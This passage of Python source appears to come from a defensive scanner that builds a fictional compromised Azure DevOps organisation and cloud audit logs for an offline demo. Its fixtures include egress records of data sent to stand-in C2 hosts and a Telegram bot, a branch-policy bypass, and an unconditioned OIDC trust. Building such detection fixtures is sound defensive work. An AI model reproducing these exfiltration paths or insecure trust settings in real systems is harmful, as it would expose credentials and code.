         "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::1:assumed-role/deploy/wfx-4242"}},
    ]}), encoding="utf-8")
    (d / "iam-auth.json").write_text(json.dumps({"RoleDetailList": [
        {"RoleName": "deploy", "CreateDate": "2026-01-01T00:00:00Z", "AssumeRolePolicyDocument": {"Statement": [
            {"Effect": "Allow", "Principal": {"Federated": f"arn:aws:iam::1:oidc-provider/{vstoken}"}, "Action": "sts:AssumeRoleWithWebIdentity",
             "Condition": {"StringEquals": {f"{vstoken}:sub": SUBJECT}}}]}},
        {"RoleName": "legacy-gh", "CreateDate": "2026-01-01T00:00:00Z", "AssumeRolePolicyDocument": {"Statement": [
            {"Effect": "Allow", "Principal": {"Federated": "arn:aws:iam::1:oidc-provider/token.actions.githubusercontent.com"},
             "Action": "sts:AssumeRoleWithWebIdentity"}]}},
    ], "UserDetailList": []}), encoding="utf-8")
    (d / "entra-audit.json").write_text(json.dumps({"value": [
        {"activityDateTime": "2026-11-15T05:00:00Z", "activityDisplayName": "Update application",
         "initiatedBy": {"user": {"userPrincipalName": "svc@acme.test"}},
         "targetResources": [{"displayName": "ci-app", "modifiedProperties": [
             {"displayName": "FederatedIdentityCredentials",
              "newValue": json.dumps([{"name": "wfx-ci-1a2b", "issuer": f"https://{vstoken}", "subject": SUBJECT}])}]}]},
    ]}), encoding="utf-8")
    (d / "entra-signin.json").write_text(json.dumps([
        {"createdDateTime": "2026-11-15T06:00:00Z", "appId": "04b07795-8ddb-461a-bbee-02f9e1bf7b46", "userPrincipalName": "admin@acme.test",
         "ipAddress": C2_V1, "isInteractive": False},
    ]), encoding="utf-8")
    (d / "gcp.json").write_text(json.dumps([
        {"timestamp": "2026-11-15T03:00:20Z", "protoPayload": {
            "methodName": "GenerateAccessToken", "resourceName": "projects/-/serviceAccounts/deploy@p.iam.gserviceaccount.com",
            "authenticationInfo": {"principalSubject": f"principal://iam.googleapis.com/projects/1/locations/global/workloadIdentityPools/ado/subject/{SUBJECT}"},
            "requestMetadata": {"callerIp": "20.1.2.3"}}},
    ]), encoding="utf-8")
    (d / "vault.log").write_text("\n".join(json.dumps(x) for x in [
        {"type": "response", "time": "2026-11-15T03:00:30Z", "request": {"path": "auth/jwt/login", "remote_address": C2_V3}, "auth": {"metadata": {"role": "ci"}}},
    ]) + "\n", encoding="utf-8")
    (d / "k8s.json").write_text(json.dumps([
        {"kind": "Event", "auditID": "a1", "verb": "create", "objectRef": {"resource": "serviceaccounts", "subresource": "token"},
         "requestReceivedTimestamp": "2026-11-15T03:00:40Z", "sourceIPs": [C2_V3], "user": {"username": "system:serviceaccount:ci:deployer"}},
    ]), encoding="utf-8")
    # Azure DevOps audit log as exported from Organisation settings -> Auditing (PascalCase keys).
    (d / "ado-audit.json").write_text(json.dumps([
        {"Id": "1", "ActionId": "Git.RepositoryCreated", "Timestamp": "2026-10-20T10:00:00Z", "ActorUPN": "release-bot@acme.test",
         "IpAddress": "20.9.9.9", "AuthenticationMechanism": "PAT", "ProjectName": PROJECT},
        {"Id": "2", "ActionId": "Git.RefUpdatePoliciesBypassed", "Timestamp": "2026-11-15T03:20:00Z", "ActorUPN": "release-bot@acme.test",
         "IpAddress": C2_V2, "AuthenticationMechanism": "PAT", "ProjectName": PROJECT, "Data": json.dumps({"RepoName": "infected", "RefName": "refs/heads/main"}),
         "Details": "release-bot bypassed policies on refs/heads/main"},
    ]), encoding="utf-8")
    (d / "egress.log").write_text(
        f"2026-11-15T03:00:10Z agent-7 ALLOW tcp {C2_V2}:8080 POST /exfil bytes=81234\n"
        f"2026-11-15T03:00:11Z agent-7 ALLOW tcp {TG_API}:443 GET /bot{BOT_TOKEN}/sendDocument\n"
        f"2026-11-15T03:00:12Z agent-7 ALLOW tcp {RAW_IP}:8081 POST /upload bytes=4096\n",
        encoding="utf-8",
    )
    return ["cloudtrail:" + str(d / "cloudtrail.json"), str(d / "iam-auth.json"), str(d / "entra-audit.json"), str(d / "entra-signin.json"),
            str(d / "gcp.json"), "vault-audit:" + str(d / "vault.log"), str(d / "k8s.json"), str(d / "ado-audit.json"), "egress:" + str(d / "egress.log")]


def write_clean_egress(d: Path) -> str:
    d.mkdir(parents=True, exist_ok=True)
    (d / "egress.log").write_text("2026-11-15T03:00:10Z agent-7 ALLOW tcp 13.107.42.20:443 GET /acme/_apis\n", encoding="utf-8")
    return "egress:" + str(d / "egress.log")


# ---------------------------------------------------------------------------- `wfx-loot demo`

DEMO_CLEAN_PROJECT = "docs"
DEMO_TOKEN = "demo" + "x" * 48  # fictitious PAT: only the simulated API ever sees it
_MARKER = ".wfx-loot-demo"


def build_demo(data: Path) -> dict:
    """Write the sample organisation 'acme' under `data` and return the scan inputs and the simulated API.

    * acme/web/infected - tripped by every repository checklist item (sandwich commit, probe PRs, deleted runs,
      loot artifact, exposed service connections, ...); imported from an affected GitHub repository.
    * acme/docs/clean - hardened: branch policies, scoped job token, workload identity, no findings.
    * local/demo, local/hopcli - local clones mirrored from affected GitHub repositories (Module 1.1/1.2).
    * logs/ - CloudTrail, IAM, Entra, GCP, Vault, Kubernetes, Azure DevOps audit and egress exports.
    """
    if data.exists():
        if not (data / _MARKER).is_file():
            raise FileExistsError(f"{data} exists and was not created by `wfx-loot demo`; choose another --out")
        from wfx_loot.scan import _rmtree

        _rmtree(data)
    data.mkdir(parents=True)
    (data / _MARKER).write_text("Created by `wfx-loot demo`: synthetic sample data, safe to delete.\n", encoding="utf-8")
    repos = data / "repos"
    info = build_infected(repos / "infected")
    clean = build_clean(repos / "clean")
    build_tiny(repos / "demo", upstream="appseed-projects5/demo")
    build_tiny(repos / "hopcli", upstream="samuelbanapour/hopcli")
    csv = data / "affected_repos.csv"
    csv.write_text(f"repo,version\n{INFECTED},v2\nhttps://dev.azure.com/{ORG}/{PROJECT}/_git/upstream-web,\n", encoding="utf-8")
    az = FakeAzureDevOps()
    ado_for_infected(az, info)
    ado_for_clean(az, clean, project=DEMO_CLEAN_PROJECT, org_listing=False)
    listing = az.routes[f"dev.azure.com/{ORG}/_apis/git/repositories"][1]
    listing["value"].append(clean_listing(DEMO_CLEAN_PROJECT))
    listing["count"] = len(listing["value"])
    registry, _ = fake_registry()
    return {
        "az": az, "registry": registry, "info": info, "data": data,
        "locals": [f"{repos / 'infected'}={INFECTED}", f"{repos / 'clean'}={ORG}/{DEMO_CLEAN_PROJECT}/clean",
                   str(repos / "demo"), str(repos / "hopcli")],
        "iocs": [str(extra_iocs(data, info))], "csv": str(csv), "logs": write_logs(data / "logs"),
    }


def run_demo(out: Path, progress=None) -> dict:
    """Build the sample data under out/sample-data and scan it with the simulated Azure DevOps API.
    Offline: GET requests go to the in-memory fakes only and nothing is cloned."""
    from datetime import datetime, timezone

    from wfx_loot.iocs import load_iocs
    from wfx_loot.scan import Scan, ScanConfig

    demo = build_demo(out / "sample-data")
    cfg = ScanConfig(
        since=load_iocs().window_start, until=datetime.now(timezone.utc), out_dir=out, orgs=[ORG], locals=demo["locals"],
        token=DEMO_TOKEN, ioc_files=demo["iocs"], affected_csv=demo["csv"], log_paths=demo["logs"], fetch_logs=True,
        registry_lookups=True, no_clone=True, workers=2, ado_transport=demo["az"].transport(), registry_transport=demo["registry"],
    )
    report = Scan(cfg, progress).run()
    report.setdefault("scan", {})["demo"] = True
    return report
